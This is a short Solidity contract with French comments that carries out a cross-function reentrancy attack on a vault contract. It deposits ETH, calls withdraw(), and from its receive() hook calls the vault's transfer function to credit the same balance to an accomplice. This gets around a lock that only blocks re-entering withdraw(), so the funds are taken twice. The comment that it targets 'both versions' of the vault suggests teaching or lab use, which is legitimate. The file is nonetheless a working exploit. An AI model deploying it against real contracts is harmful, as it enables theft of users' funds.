// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface ICoffreTransfert {
    function deposit() external payable;
    function transferer(address vers, uint256 montant) external;
    function withdraw() external;
}

/// @notice Attaque les deux versions du coffre, car elles ont la meme interface.
/// La mise est recue en ETH, et le meme solde est donne au complice, qui le retire ensuite.
contract AttaqueCoffreTransfert {
    ICoffreTransfert public immutable coffre;
    address public immutable complice;

    constructor(address c, address leComplice) {
        coffre = ICoffreTransfert(c);
        complice = leComplice;
    }

    function attaquer() external payable {
        coffre.deposit{value: msg.value}();
        coffre.withdraw();
    }

    /// Executee pendant withdraw() : rappeler withdraw() est interdit par le verrou,
    /// alors on appelle une AUTRE fonction du coffre.
    receive() external payable {
        coffre.transferer(complice, msg.value);
    }
}
